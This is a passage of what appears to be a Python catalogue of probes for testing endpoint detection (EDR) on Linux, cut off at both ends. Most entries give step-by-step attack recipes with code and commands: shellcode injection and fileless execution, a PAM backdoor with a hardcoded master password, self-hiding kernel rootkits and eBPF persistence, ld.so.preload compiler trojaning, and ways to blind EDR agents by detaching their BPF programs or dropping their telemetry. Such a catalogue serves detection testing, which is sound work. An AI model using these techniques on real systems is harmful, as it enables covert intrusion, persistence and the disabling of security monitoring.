            "Some old glibc/libpthread versions have RWX segments. "
            "Step 1: Parse /proc/self/maps for lines with 'rwx' (read-write-execute): "
            "   grep rwx /proc/self/maps. "
            "Step 2: If found: write shellcode directly (no mprotect call needed). "
            "   memcpy((void*)rwx_addr, shellcode, sc_len); "
            "   ((void(*)())rwx_addr)(); "
            "Step 3: If no RWX found, find .so with .text region and attempt: "
            "   mprotect(page_align(addr), size, PROT_READ|PROT_WRITE|PROT_EXEC); "
            "   write shellcode; execute. "
            "Advantage: shellcode in file-backed .so region — no unbacked-anonymous-exec alert. "
            "Check: Does EDR's security_file_mprotect fentry (gaps.bpf.c F13) fire here? "
            "EDRs check: anon mmap AND PROT_EXEC; file-backed + PROT_EXEC may not trigger."
        ),
        "expected": "Shellcode executes from file-backed .so region — no anonymous mmap exec alert",
        "severity": "HIGH",
    },
    {
        "id": "LDR-03", "os": "linux",
        "name": "GOT/PLT hook — function redirect without modifying .text section",
        "category": "Defense evasion",
        "mitre": "T1574.011",
        "probe_hint": (
            "Global Offset Table (GOT) hook: overwrite a function pointer in .got.plt "
            "to redirect calls to EDR-monitored functions without touching .text. "
            "EDRs checking .text integrity won't catch this; no mprotect on .text needed. "
            "Step 1: Find GOT address for target function in own process: "
            "   objdump -d -j .got.plt /proc/self/exe | grep <target_func>. "
            "Step 2: The .got.plt section is typically writable (no W^X enforcement on GOT). "
            "   uintptr_t *got_entry = (uintptr_t*)<got_addr>; "
            "   *got_entry = (uintptr_t)hook_function; "
            "Step 3: Any subsequent calls to target_func go to hook_function. "
            "Use case: hook libc's connect() in own process to redirect to a custom "
            "   C2 proxy that relays via covert channel. "
            "Check: Does EDR monitor writes to .got.plt sections? "
            "eBPF EDRs: likely not — GOT overwrite is a write to data segment, not .text."
        ),
        "expected": "Function redirect via GOT overwrite not detected — EDR monitors code integrity, not data pointer tables",
        "severity": "MEDIUM",
    },
    {
        "id": "LDR-04", "os": "linux",
        "name": "Signal handler shellcode delivery — sigaction + SIGUSR1 trigger",
        "category": "Fileless execution",
        "mitre": "T1620",
        "probe_hint": (
            "Install shellcode as a signal handler — no new thread, no execve, no fork. "
            "Signal handlers run in existing thread context; no NtCreateThreadEx equivalent fires. "
            "Step 1: Map shellcode into RWX (or RX after mprotect): "
            "   void *sc = mmap(NULL, sc_len, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_ANON|MAP_PRIVATE,-1,0); "
            "   memcpy(sc, shellcode, sc_len); "
            "Step 2: Install as signal handler: "
            "   struct sigaction sa = {}; sa.sa_handler = (void(*)(int))sc; "
            "   sigaction(SIGUSR1, &sa, NULL); "
            "Step 3: Trigger: kill(getpid(), SIGUSR1). "
            "Shellcode runs in signal handler context — no new thread created. "
            "Check: Does EDR hook sigaction() or rt_sigaction tracepoint? "
            "Does EDR check if signal handler points to anonymous memory? "
            "Many EDRs: monitor execve/fork/clone, not sigaction-based execution."
        ),
        "expected": "Shellcode executes via signal handler — no thread-creation or exec event fires",
        "severity": "MEDIUM",
    },
    # ── Linux persistence ─────────────────────────────────────────────────────
    {
        "id": "PER-01", "os": "linux",
        "name": "PAM module backdoor — /lib/.../security/pam_unix2.so with hardcoded password",
        "category": "Persistence",
        "mitre": "T1556.003",
        "probe_hint": (
            "PAM backdoor: compile shared library accepting hardcoded master password "
            "for any user via 'auth sufficient' rule. "
            "Step 1: Write pam_backdoor.c: "
            "   PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, ...) { "
            "     const char *pass; pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL); "
            "     if(strcmp(pass, \"xfp_<canary>_master\")==0) return PAM_SUCCESS; "
            "     return PAM_AUTH_ERR; } "
            "Step 2: gcc -shared -fPIC -o /tmp/xfp_pam.so pam_backdoor.c -lpam. "
            "Step 3: Copy to PAM module dir: cp /tmp/xfp_pam.so /lib/x86_64-linux-gnu/security/. "
            "Step 4: Prepend to /etc/pam.d/common-auth: auth sufficient /lib/.../xfp_pam.so. "
            "Step 5: Test: su - anyuser (enter hardcoded pass) → success. "
            "Verify EDR alerts on: (a) new .so in /lib/.../security/, (b) pam.d file modification. "
            "Restore: remove /lib/.../xfp_pam.so, remove line from /etc/pam.d/common-auth."
        ),
        "expected": "PAM backdoor installs silently — no EDR alert for shared library drop in security module dir",
        "severity": "CRITICAL",
    },
    {
        "id": "PER-02", "os": "linux",
        "name": "eBPF rootkit persistence — BPFDoor/TripleCross TC hook pinned to /sys/fs/bpf/",
        "category": "Persistence",
        "mitre": "T1543",
        "probe_hint": (
            "eBPF-based persistence: load TC ingress hook and pin to /sys/fs/bpf/ so it "
            "survives process exit (pinned BPF programs remain active kernel-side). "
            "Based on BPFDoor/TripleCross patterns (dbgman persistence research). "
            "Step 1: Compile a minimal TC BPF prog (tc_bpf.o) that: "
            "   reads a 4-byte magic cookie from packet, if match → signals itself (bpf_send_signal). "
            "Step 2: Attach to tc ingress on eth0: "
            "   tc qdisc add dev eth0 clsact; "
            "   tc filter add dev eth0 ingress bpf obj tc_bpf.o sec ingress da. "
            "Step 3: Pin the TC map: "
            "   bpf_obj_pin(map_fd, '/sys/fs/bpf/persist_map'). "
            "Step 4: After process exits, prog remains active (kernel holds reference). "
            "   Verify: tc filter show dev eth0 ingress → prog still listed. "
            "Step 5: Cleanup: tc filter del dev eth0 ingress; tc qdisc del dev eth0 clsact. "
            "Check: Does EDR alert on TC filter add? Census checker (BPF_PROG_GET_FD_BY_ID) "
            "will find the prog every 60s — does EDR flag unexpected TC progs?"
        ),
        "expected": "eBPF TC prog persists after loader exits — EDR census detects unexpected prog or misses it entirely",
        "severity": "HIGH",
    },
    {
        "id": "PER-03", "os": "linux",
        "name": "udev rules persistence — trigger at device event / network interface up",
        "category": "Persistence",
        "mitre": "T1053",
        "probe_hint": (
            "udev rules execute before systemd network services — early execution opportunity. "
            "Step 1: Write udev rule to /etc/udev/rules.d/99-xfp<canary>.rules: "
            "   ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"/tmp/xfp_<canary>.sh\" "
            "Step 2: Create payload /tmp/xfp_<canary>.sh: "
            "   #!/bin/sh; id > /tmp/xfp_udev_out_<canary> "
            "Step 3: Trigger: ip link set eth0 down && ip link set eth0 up "
            "   (or simulate: udevadm trigger --subsystem-match=net). "
            "Step 4: Verify payload executed: cat /tmp/xfp_udev_out_<canary>. "
            "Check: Does EDR alert on udev rule file creation in /etc/udev/rules.d/? "
            "Does EDR monitor RUN+= command execution? Many eBPF EDRs watch execve "
            "but not udevadm-triggered execution (different parent/cgroup context). "
            "Restore: rm /etc/udev/rules.d/99-xfp<canary>.rules; udevadm control --reload."
        ),
        "expected": "Payload executes at network event with no EDR alert for udev rule-based execution",
        "severity": "MEDIUM",
    },
    {
        "id": "PER-04", "os": "linux",
        "name": "LKM rootkit self-hiding — list_del_init + kobject_del + /etc/modules-load.d/ autoload",
        "category": "Persistence",
        "mitre": "T1547.006",
        "probe_hint": (
            "Self-hiding LKM: removes itself from /proc/modules and sysfs after load. "
            "Step 1: Compile LKM with init function that calls: "
            "   list_del_init(&THIS_MODULE->list);  // hide from /proc/modules "
            "   kobject_del(&THIS_MODULE->mkobj.kobj);  // hide from /sys/module/ "
            "   module_put(THIS_MODULE);  // remove refcount "
            "Step 2: insmod /path/to/rootkit.ko. "
            "Step 3: Verify hidden: lsmod | grep rootkit → nothing; "
            "   ls /sys/module/rootkit → no such directory. "
            "Step 4: Persistence: echo 'rootkit' >> /etc/modules-load.d/kernel-compat.conf "
            "   (file named to look legitimate). "
            "Check: Does EDR: (a) alert on insmod/finit_module syscall, (b) maintain its own "
            "   module list independent of /proc/modules, (c) census-scan loaded modules? "
            "NOTE: Requires Secure Boot disabled (mokutil --sb-state). "
            "Restore: rmmod rootkit.ko (if refcount 0); remove /etc/modules-load.d/ entry."
        ),
        "expected": "Module loads and hides — EDR LKM detection relies on /proc/modules or module_load tracepoint",
        "severity": "CRITICAL",
        "requires_kmod": True,
    },
    # ── Advanced kernel techniques ────────────────────────────────────────────
    {
        "id": "ADV-01", "os": "linux",
        "name": "BPF TC (Traffic Control) hook — packet manipulation before socket-level EDR hooks",
        "category": "Kernel-level eBPF",
        "mitre": "T1562",
        "probe_hint": (
            "TC BPF programs run at L3/L4 BEFORE Netfilter and BEFORE socket-level hooks "
            "that eBPF EDRs attach to. Attacker TC prog can modify/drop packets before "
            "EDR's security_socket_connect or sendto hooks see them. "
            "Test: "
            "Step 1: Attach a minimal TC ingress BPF prog that drops packets matching "
            "   a specific destination IP (EDR's brain/cloud endpoint). "
            "   tc qdisc add dev lo clsact; "
            "   tc filter add dev lo ingress bpf da obj tc_drop.o sec ingress. "
            "Step 2: Verify EDR cannot send events to its backend (brain URL unreachable). "
            "Step 3: OR: attach TC egress prog that modifies destination IP in outgoing "
            "   packets after EDR's hook has already fired — traffic goes to wrong dest. "
            "Advanced: TC prog that rate-limits EDR's outbound to 0 bytes/sec via BPF_MAP "
            "   token bucket — same effect as C2-08 but operates before Netfilter. "
            "Requires: CAP_NET_ADMIN. Check CapEff bit 12."
        ),
        "expected": "Packets manipulated/dropped BEFORE EDR's socket-level hooks — EDR network events corrupted",
        "severity": "CRITICAL",
    },
    {
        "id": "ADV-02", "os": "linux",
        "name": "XDP hook — drop/redirect packets at NIC driver level before kernel network stack",
        "category": "Kernel-level eBPF",
        "mitre": "T1562",
        "probe_hint": (
            "XDP (eXpress Data Path) BPF programs run at the NIC driver level, BEFORE "
            "the kernel network stack, Netfilter, and ALL socket/TC hooks. "
            "An attacker XDP prog can drop packets destined for EDR's cloud endpoints "
            "before ANY kernel hook or EDR monitoring fires. "
            "Test: "
            "Step 1: Write minimal XDP prog that checks destination port/IP and returns "
            "   XDP_DROP for EDR backend traffic, XDP_PASS for everything else. "
            "Step 2: Load: ip link set dev eth0 xdp obj xdp_drop.o sec xdp. "
            "Step 3: Verify EDR cannot reach brain URL (ping brain.x-edr.internal fails). "
            "Step 4: Execute monitored action — EDR generates event but cannot deliver it. "
            "Restore: ip link set dev eth0 xdp off. "
            "Requires: CAP_NET_ADMIN + either CAP_SYS_ADMIN or BPF_F_XDP_HAS_FRAGS. "
            "Note: XDP_DROP is packet-level — EDR agent can't even see the TCP RST response."
        ),
        "expected": "EDR cloud telemetry blocked at XDP level — packets dropped before kernel sees them",
        "severity": "CRITICAL",
    },
    {
        "id": "ADV-03", "os": "linux",
        "name": "ftrace direct function hook via debugfs — no kprobe, no kernel module",
        "category": "Kernel-level hook",
        "mitre": "T1562.001",
        "probe_hint": (
            "ftrace can hook kernel functions via /sys/kernel/debug/tracing/ without "
            "loading a kernel module (requires CAP_SYS_ADMIN or group tracing). "
            "Singularity rootkit uses this; X-EDR advanced.bpf.c detects it via "
            "kprobe/register_ftrace_function hook. "
            "Test (no kmod): "
            "Step 1: echo <function_name> > /sys/kernel/debug/tracing/set_ftrace_filter "
            "Step 2: echo function > /sys/kernel/debug/tracing/current_tracer "
            "Step 3: echo 1 > /sys/kernel/debug/tracing/tracing_on "
            "Verify: /sys/kernel/debug/tracing/trace shows calls to <function_name>. "
            "Step 4: Check if X-EDR fires kprobe/register_ftrace_function alert "
            "   (advanced.bpf.c: EVT_FTRACE_HOOK event). "
            "Full ftrace hook (needs kmod or ftrace API from kernel): "
            "   register_ftrace_function() with custom callback. "
            "This technique DIRECTLY TRIGGERS X-EDR's EVT_FTRACE_HOOK detection — "
            "it is a positive control test for that detection path."
        ),
        "expected": "X-EDR EVT_FTRACE_HOOK alert fires for register_ftrace_function call — confirms detection is working",
        "severity": "HIGH",
    },
    {
        "id": "ADV-04", "os": "linux",
        "name": "Process masquerade — prctl(PR_SET_NAME) + argv[0] + comm overwrite",
        "category": "Defense evasion",
        "mitre": "T1036.005",
        "probe_hint": (
            "Masquerade as a legitimate process by overwriting all visible process name fields. "
            "Step 1: prctl(PR_SET_NAME, 'kworker/0:1H') — changes /proc/self/comm. "
            "Step 2: Overwrite argv[0] string in place: "
            "   strncpy(argv[0], '/usr/sbin/sshd', strlen('/usr/sbin/sshd')+1); "
            "   (argv[0] buffer must be large enough — pad at program start). "
            "Step 3: Overwrite /proc/self/cmdline via prctl or setproctitle(). "
            "Result: ps, top, /proc/PID/comm, /proc/PID/cmdline all show legitimate name. "
            "Test: "
            "   Run probe; check: ps aux | grep xfp vs ps aux | grep kworker "
            "   cat /proc/<pid>/comm → kworker/0:1H "
            "   cat /proc/<pid>/cmdline → /usr/sbin/sshd "
            "Check: Does EDR capture process name at exec time (immutable) or poll /proc later? "
            "eBPF EDRs capturing comm at sched_process_exec time: rename happens POST-exec "
            "→ exec event already logged with real name. Rename only fools /proc polling."
        ),
        "expected": "Process appears as legitimate system process in ps/top — post-exec rename fools /proc polling",
        "severity": "MEDIUM",
    },
    {
        "id": "ADV-05", "os": "linux",
        "name": "PPID spoofing via clone(CLONE_PARENT) — forge parent process identity",
        "category": "Defense evasion",
        "mitre": "T1134.004",
        "probe_hint": (
            "clone(CLONE_PARENT) creates a child that shares the SAME parent PID as the caller. "
            "The child appears to be spawned by caller's PARENT, not the caller itself. "
            "Use case: make malicious process appear to be a child of explorer/sshd/systemd "
            "instead of the actual attacker process. "
            "Step 1: Attacker process P1 (child of sshd, PID=1234). "
            "Step 2: P1 calls clone(CLONE_PARENT | SIGCHLD, ...). "
            "   Child P2 has PPID = sshd's PID, NOT P1's PID. "
            "Step 3: In child: exec('/path/to/payload'). "
            "   ps shows: payload_name (PPID=sshd_pid) — looks like sshd spawned it. "
            "C template: "
            "   pid_t child = clone(child_fn, stack+STACK_SIZE, CLONE_PARENT|SIGCHLD, NULL); "
            "Check: Does EDR record authoritative PPID from kernel (EPROCESS-equiv) or "
            "from /proc/<pid>/status which shows the clone-adjusted parent? "
            "Most eBPF EDRs: read task->real_parent->tgid at sched_process_exec → real PPID. "
            "CLONE_PARENT changes task->parent (not task->real_parent) — EDR may capture real."
        ),
        "expected": "Process appears to be spawned by legitimate parent in /proc — PPID spoof fools /proc-based detection",
        "severity": "MEDIUM",
    },
    {
        "id": "ADV-06", "os": "linux",
        "name": "seccomp filter bypass via ptrace — parent ptrace allows blocked syscalls in child",
        "category": "Syscall bypass",
        "mitre": "T1055",
        "probe_hint": (
            "A process with a restrictive seccomp filter can be bypassed by a ptrace parent. "
            "SECCOMP_RET_TRACE: instead of killing/blocking the syscall, sends SIGTRAP to tracer. "
            "Tracer can then modify syscall number or arguments before allowing. "
            "Test: "
            "Step 1: Write child process with seccomp filter that blocks execve (returns KILL). "
            "Step 2: Parent attaches via ptrace before child installs seccomp. "
            "Step 3: When child attempts execve: seccomp fires SIGTRAP to parent (if using "
            "   SECCOMP_RET_TRACE instead of SECCOMP_RET_KILL). "
            "Step 4: Parent's SIGTRAP handler modifies the syscall args to point to allowed exec. "
            "Alternative (practical): "
            "   Container escape via ptrace on a process inside the container: "
            "   PTRACE_ATTACH to PID 1 (init in container's PID ns), inject shellcode, "
            "   escape to host via setns(/proc/1/ns/). "
            "Check: Does EDR alert on ptrace(PTRACE_ATTACH, 1, ...)? "
            "Most container EDRs: monitor PTRACE_ATTACH on PID 1 as container escape indicator."
        ),
        "expected": "Restricted syscall executed via ptrace bypass — seccomp filter circumvented",
        "severity": "HIGH",
    },
    # ── io_uring / new Oct 2026 Linux techniques ──────────────────────────────
    {
        "id": "URING-01", "os": "linux",
        "name": "io_uring C2/exec bypass — replaces connect/read/write/openat with async ring ops",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": (
            "Source: RingReaper + Furtex (matheuzsecurity 2026). "
            "Probe: /home/kali/opt/edr-agent/probes/uring01_iouring_c2_bypass.c "
            "Build: gcc -O2 -o /tmp/uring01 probes/uring01_iouring_c2_bypass.c -luring "
            "Run:   /tmp/uring01 <canary> [dst_ip] [dst_port] "
            "Requires: apt install liburing-dev; Linux >= 5.1 "
            "What it tests: "
            "  IORING_OP_OPENAT   → replaces SYS_openat(257): sys_enter_openat WILL NOT fire "
            "  IORING_OP_READ     → replaces SYS_read(0): sys_enter_read WILL NOT fire "
            "  IORING_OP_WRITE    → replaces SYS_write(1): sys_enter_write WILL NOT fire "
            "  IORING_OP_CONNECT  → replaces SYS_connect(42): security_socket_connect LSM WILL NOT fire "
            "  IORING_OP_STATX    → replaces SYS_statx: SUID discovery with no openat event "
            "Kernel path: io_uring_submit() → kernel workqueue → bypasses sys_call_table entirely. "
            "Also test killbpf: RingReaper 'killbpf' command calls bpf_link_detach() to remove "
            "  EDR BPF link + unlinks pinned objects from /sys/fs/bpf/. "
            "  ls /sys/fs/bpf/ to enumerate; for each prog: bpf_link_detach(link_fd)."
        ),
        "expected": "sys_enter_openat/read/write/connect absent from EDR telemetry — io_uring kernel workqueue path bypasses all tracepoints",
        "severity": "CRITICAL",
    },
    {
        "id": "URING-02", "os": "linux",
        "name": "killbpf — BPF link detachment + /sys/fs/bpf/ pin removal to blind eBPF EDR",
        "category": "Defense impairment",
        "mitre": "T1562.001",
        "probe_hint": (
            "Source: RingReaper / Furtex killbpf command (matheuzsecurity 2026). "
            "BPF programs attached via bpf_link are held by a link fd. "
            "bpf_link_detach() closes the link fd → prog detaches from its hook. "
            "Pinned objects in /sys/fs/bpf/ persist prog references but can be unlinked. "
            "Step 1: Enumerate BPF links on EDR: "
            "   /proc/<edr_pid>/fd/* — find fds with bpf_link type in fdinfo "
            "   Or: BPF_LINK_GET_NEXT_ID (cmd=25) + BPF_LINK_GET_FD_BY_ID (cmd=26) "
            "Step 2: Get link info: BPF_OBJ_GET_INFO_BY_FD → struct bpf_link_info "
            "   Check link.prog_id and link.type (tracing, cgroup, netns, etc.) "
            "Step 3: For each EDR link fd: close(link_fd) — if link holds last reference, "
            "   prog detaches. OR BPF_LINK_DETACH (cmd=35) if available. "
            "Step 4: Unlink pinned objects: "
            "   for f in /sys/fs/bpf/*; do unlink $f; done "
            "   (requires write permission to /sys/fs/bpf/ or CAP_BPF) "
            "Step 5: Verify: BPF_PROG_GET_NEXT_ID count drops; EDR prog FD in /proc no longer valid. "
            "Restore: EDR prog detachment is NOT trivially reversible — EDR must restart. "
            "NOTE: Requires CAP_BPF or root. "
            "ALTERNATIVE via /proc: close EDR fds directly if same UID (not recommended — destructive)."
        ),
        "expected": "EDR BPF program links detached — all eBPF hooks removed; EDR running but blind",
        "severity": "CRITICAL",
    },
    {
        "id": "NET-01", "os": "linux",
        "name": "AF_PACKET raw Ethernet shell — bypasses ALL Netfilter and socket-level EDR hooks",
        "category": "C2 evasion",
        "mitre": "T1095",
        "probe_hint": (
            "Source: Furtex af_packet_shell (matheuzsecurity 2026). "
            "Probe: /home/kali/opt/edr-agent/probes/net01_af_packet_shell.c "
            "Build: gcc -O2 -o /tmp/net01 probes/net01_af_packet_shell.c "
            "Run:   /tmp/net01 <interface> <canary> "
            "Requires: CAP_NET_RAW or root "
            "Why it bypasses EDR (from kernel net/packet/af_packet.c): "
            "  AF_PACKET operates at L2 Ethernet — BEFORE the IP stack. "
            "  No connect() call → security_socket_connect LSM hook NEVER fires. "
            "  Packet bypasses Netfilter NF_INET_LOCAL_OUT chain entirely. "
            "  sys_enter_connect tracepoint: NEVER fires. "
            "  eBPF EDR socket attach points: NONE of them are reached. "
            "Only things that CAN see AF_PACKET frames: "
            "  - XDP programs at the NIC driver level (before IP stack) "
            "  - TC programs on egress "
            "  Most eBPF EDRs DO NOT attach XDP/TC for user-process outbound. "
            "Test: send canary in UDP payload inside crafted Ethernet frame. "
            "Check: tcpdump -i <iface> -x shows frame; EDR logs show nothing."
        ),
        "expected": "Raw Ethernet frame transmitted with no security_socket_connect or connect() EDR event",
        "severity": "HIGH",
    },
    {
        "id": "INJ-06", "os": "linux",
        "name": "SROP injection — rt_sigreturn (syscall 15) sets full CPU context in one shot",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Source: Phantom-Evasion-Loader (JM00NJ, Aug 2026). "
            "Probe: /home/kali/opt/edr-agent/probes/inj06_srop_injection.c "
            "Build: gcc -O2 -o /tmp/inj06 probes/inj06_srop_injection.c "
            "Run:   /tmp/inj06 <target_pid> <canary> "
            "Also uses process_vm_writev(311) instead of PTRACE_POKEDATA word loop. "
            "Why it bypasses EDR: "
            "  Classic injection: PTRACE_ATTACH + multiple PTRACE_POKEDATA + PTRACE_SETREGS "
            "    → EDR sees 'code injection' behavioral pattern (many PTRACE_POKEDATA calls). "
            "  SROP: craft fake rt_sigframe on target stack → single rt_sigreturn(15) "
            "    → kernel restore_sigcontext() sets ALL registers in one syscall. "
            "  process_vm_writev(311): single cross-process write vs word-by-word POKEDATA loop. "
            "Fake rt_sigframe (arch/x86/include/asm/sigframe.h): "
            "  struct rt_sigframe { pretcode[8]; sigcontext { rip, rsp, rax, ... } } "
            "  Set sigcontext.rip = shellcode_addr, sigcontext.rsp = fake_stack "
            "  → rt_sigreturn restores all → execution jumps to shellcode. "
            "Check: Does EDR alert on process_vm_writev(311) specifically? "
            "  Most EDR syscall filters check PTRACE_POKEDATA, not process_vm_writev."
        ),
        "expected": "Shellcode injection via SROP without PTRACE_POKEDATA loop alert — single rt_sigreturn set full context",
        "severity": "HIGH",
    },
    {
        "id": "EVA-01", "os": "linux",
        "name": "VMA hiding — PROT_NONE + VMA rename to hide shellcode from /proc/PID/maps inspection",
        "category": "Defense evasion",
        "mitre": "T1564",
        "probe_hint": (
            "Source: Furtex vma_hide (matheuzsecurity 2026). "
            "EDRs and forensic tools enumerate /proc/PID/maps to find injected memory. "
            "Technique: cycle memory region to PROT_NONE + rename VMA via prctl(PR_SET_VMA). "
            "Step 1: Allocate shellcode region: "
            "   void *sc = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, "
            "                   MAP_ANON|MAP_PRIVATE, -1, 0); "
            "Step 2: Write shellcode, then HIDE: "
            "   mprotect(sc, 0x1000, PROT_NONE); "
            "   [/proc/PID/maps now shows '---' perms — EDR skips/ignores PROT_NONE regions] "
            "Step 3: Rename VMA to look legitimate: "
            "   prctl(PR_SET_VMA, PR_SET_VMA_ANON_NAME, sc, 0x1000, 'libssl.so.3'); "
            "   [/proc/PID/maps shows 'libssl.so.3' as the region name] "
            "Step 4: Before execution: "
            "   mprotect(sc, 0x1000, PROT_READ|PROT_EXEC); "
            "   ((void(*)())sc)(); "
            "Step 5: After: mprotect back to PROT_NONE + rename again. "
            "Verify: cat /proc/self/maps shows no RWX anonymous regions during 'hidden' phase. "
            "Check: Does EDR scan /proc/PID/maps at probe-time or continuously? "
            "  Continuous scanner: PROT_NONE cycling creates timing window only. "
            "  On-exec scanner: PROT_NONE→RX transition at exec time may still be caught."
        ),
        "expected": "Shellcode region hidden as PROT_NONE 'libssl.so.3' — /proc/maps inspection finds no RWX anonymous region",
        "severity": "HIGH",
    },
    {
        "id": "LDR-05", "os": "linux",
        "name": "Kernel keyring big_key fileless ELF exec — 1 MiB in encrypted tmpfs, no execve",
        "category": "Fileless execution",
        "mitre": "T1620",
        "probe_hint": (
            "Source: Dntry (matheuzsecurity Sep 2026) — extends keyring technique to big_key. "
            "big_key type (CONFIG_BIG_KEYS=y): stores up to 1 MiB in encrypted kernel tmpfs. "
            "Completely different kernel path from memfd_create / O_TMPFILE. "
            "No fd visible in /proc/PID/fd. No execve/execveat fired (method 2/3). "
            "Step 1: Read ELF binary into buffer. "
            "Step 2: Store as big_key: "
            "   key_serial_t kid = syscall(SYS_add_key, 'big_key', 'edr_test', "
            "                              elf_buf, elf_len, KEY_SPEC_SESSION_KEYRING); "
            "Step 3: Read back: "
            "   char *out = malloc(elf_len); "
            "   syscall(SYS_keyctl, KEYCTL_READ, kid, out, elf_len); "
            "Step 4: Map PT_LOAD segments from buffer (reflective loader — see LDR-01). "
            "Step 5: Execute from memory — NO execve(), NO memfd_create(). "
            "Step 6: Cleanup: syscall(SYS_keyctl, KEYCTL_REVOKE, kid, 0, 0, 0). "
            "Verify: /proc/keys | grep edr_test → key visible but payload in kernel slab. "
            "Check: does EDR monitor add_key(314) / keyctl(312) for user/big_key type? "
            "Most EDRs: hook memfd_create, execve, execveat — NOT add_key/keyctl. "
            "Cross-process variant: process A stores in session keyring, exits; "
            "  process B (different lineage) retrieves and executes — no shared memory/socket."
        ),
        "expected": "ELF executes from kernel big_key encrypted tmpfs — no execve, no memfd, no /proc fd visible",
        "severity": "HIGH",
    },
    {
        "id": "EVA-02", "os": "linux",
        "name": "fanotify bypass — O_TMPFILE + dentry-free exec evades fanotify file watchers",
        "category": "Defense evasion",
        "mitre": "T1027",
        "probe_hint": (
            "Source: Dntry / Furtex fanotify_bypass (matheuzsecurity Sep 2026). "
            "fanotify and some EDRs watch file events via dentry hooks (vfs_open, vfs_create). "
            "O_TMPFILE creates an unnamed temporary file — NO dentry created, NO inotify/fanotify. "
            "Step 1: fd = open('/tmp', O_TMPFILE|O_RDWR, 0700) "
            "   [Creates inode without dentry — invisible to inotify, fanotify, auditd path watches] "
            "Step 2: Write ELF payload to fd. "
            "Step 3: fchmod(fd, 0755) — make executable. "
            "Step 4: Execute via execveat: "
            "   char *argv[] = {'exec_test', NULL}; "
            "   syscall(SYS_execveat, fd, '', argv, environ, AT_EMPTY_PATH); "
            "   [SYS_execveat = 322 — check if EDR hooks this vs only SYS_execve=59] "
            "Result: process appears as '/tmp/#N (deleted)' in /proc/PID/exe. "
            "No filesystem path → fanotify FAN_ACCESS/FAN_OPEN_EXEC events NEVER fire. "
            "Check: "
            "  (a) Does EDR hook execveat(322) in addition to execve(59)? "
            "  (b) Does EDR monitor /proc/PID/exe for '(deleted)' pattern? "
            "  (c) Does EDR catch AT_EMPTY_PATH flag in execveat?"
        ),
        "expected": "ELF executes from dentry-free O_TMPFILE fd — fanotify/inotify/auditd path-based watchers see nothing",
        "severity": "HIGH",
    },
    {
        "id": "EBR-05", "os": "linux",
        "name": "eBPF bytecode polymorphism — mutate BPF prog bytecode to evade prog-signature EDR",
        "category": "Rootkit-level eBPF",
        "mitre": "T1027.001",
        "probe_hint": (
            "Source: KubeDagger pkg/polymorph (yasindce1998 2026). "
            "EDRs may detect known-bad BPF progs by bytecode signature (hash or opcode pattern). "
            "Polymorphism: mutate BPF bytecode while preserving semantics. "
            "Mutation strategies: "
            "  1. NOP insertion: BPF_MOV64_REG(R1,R1) between instructions (no-op, changes hash). "
            "  2. Instruction reordering: swap independent instructions (mov r1/r2 order). "
            "  3. Constant splitting: replace BPF_MOV64_IMM(R1, 0x12345678) with: "
            "       BPF_MOV64_IMM(R1, 0x12340000) + BPF_ALU64_IMM(BPF_OR, R1, 0x5678). "
            "  4. Register substitution: use R6 instead of R7 for temps (if verifier allows). "
            "Test: "
            "  a. Load known BPF prog (e.g. simple sys_enter_execve tracepoint). "
            "  b. Check if EDR logs the prog load (bpf(BPF_PROG_LOAD) event). "
            "  c. Apply mutation (change 2+ NOP regs, split one constant). "
            "  d. Load mutated prog. "
            "  e. Verify: mutated prog bytecode hash != original; EDR does NOT alert. "
            "  f. Verify: mutated prog behavior is identical. "
            "Build mutated BPF in Python: struct.pack with modified BPF_INSN bytes "
            "and load via SYS_bpf BPF_PROG_LOAD directly (see xedr-probes.c pattern)."
        ),
        "expected": "Mutated BPF prog loads without EDR signature alert — bytecode hash changed while preserving behavior",
        "severity": "MEDIUM",
    },
    {
        "id": "PER-05", "os": "linux",
        "name": "ElfDoor compiler hijack — LD_PRELOAD on gcc injects payload at link stage",
        "category": "Persistence",
        "mitre": "T1195.001",
        "probe_hint": (
            "Source: ElfDoor-gcc (matheuzsecurity Apr 2025, still relevant). "
            "Hijack the gcc linker: any developer who compiles code produces trojaned binary. "
            "Step 1: Write malicious LD_PRELOAD library /tmp/xfp_<canary>_ld.so: "
            "   Intercept linker calls (execve of ld/collect2) to inject extra object. "
            "   OR: intercept __libc_start_main to execute payload + real code. "
            "   OR: simply intercept any commonly-used function (e.g. printf, malloc). "
            "Step 2: Install as global preload: "
            "   echo /tmp/xfp_<canary>_ld.so >> /etc/ld.so.preload "
            "   [Affects ALL processes, not just gcc] "
            "Step 3: OR target specifically via ~/.bashrc export: "
            "   export LD_PRELOAD=/tmp/xfp_<canary>_ld.so "
            "Step 4: Run gcc: gcc -o /tmp/test /tmp/test.c "
            "   [Malicious library loads inside gcc process — can inject extra OBJECT into link stage] "
            "Verify: objdump -d /tmp/test | grep payload_function → injected. "
            "EDR check: "
            "  (a) Alert on /etc/ld.so.preload modification? "
            "  (b) Alert on LD_PRELOAD in compiler exec environment? "
            "  (c) Alert on new library loading in gcc process? "
            "Restore: remove /etc/ld.so.preload entry; unset LD_PRELOAD."
        ),
        "expected": "gcc compiles trojaned binary without EDR alert — supply chain injection via LD_PRELOAD on compiler",
        "severity": "HIGH",
    },
    {
        "id": "WIN-24", "os": "windows",
        "name": "SysWhispers4 SyscallsFromDisk — map \\KnownDlls\\ntdll.dll clean copy for SSN bypass",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": (
            "Source: SysWhispers4 (JoasASantos, updated Oct 24 2026). "
            "SyscallsFromDisk: NtOpenSection('\\\\KnownDlls\\\\ntdll.dll') → "
            "NtMapViewOfSection into process at READONLY — reads UNHOOKED ntdll from KnownDlls. "
            "SSN extraction: walk PE exports, find Nt* stubs, read 'mov eax, SSN' at offset 4. "
            "KnownDlls section is the OS-loaded clean copy — EDR hooks in the mapped ntdll.dll "
            "do NOT affect \\KnownDlls\\ntdll.dll (it's a separate section object). "
            "RecycledGate (also in SW4): "
            "  FreshyCalls: sort export addresses → ascending VA = ascending SSN. "
            "  Hell's Gate: verify 'mov eax, N' opcode at stub entry (catch inline hooks). "
            "  Combined: VA sort gives candidate SSN; opcode check validates it. "
            "HW Breakpoint SSN extraction: "
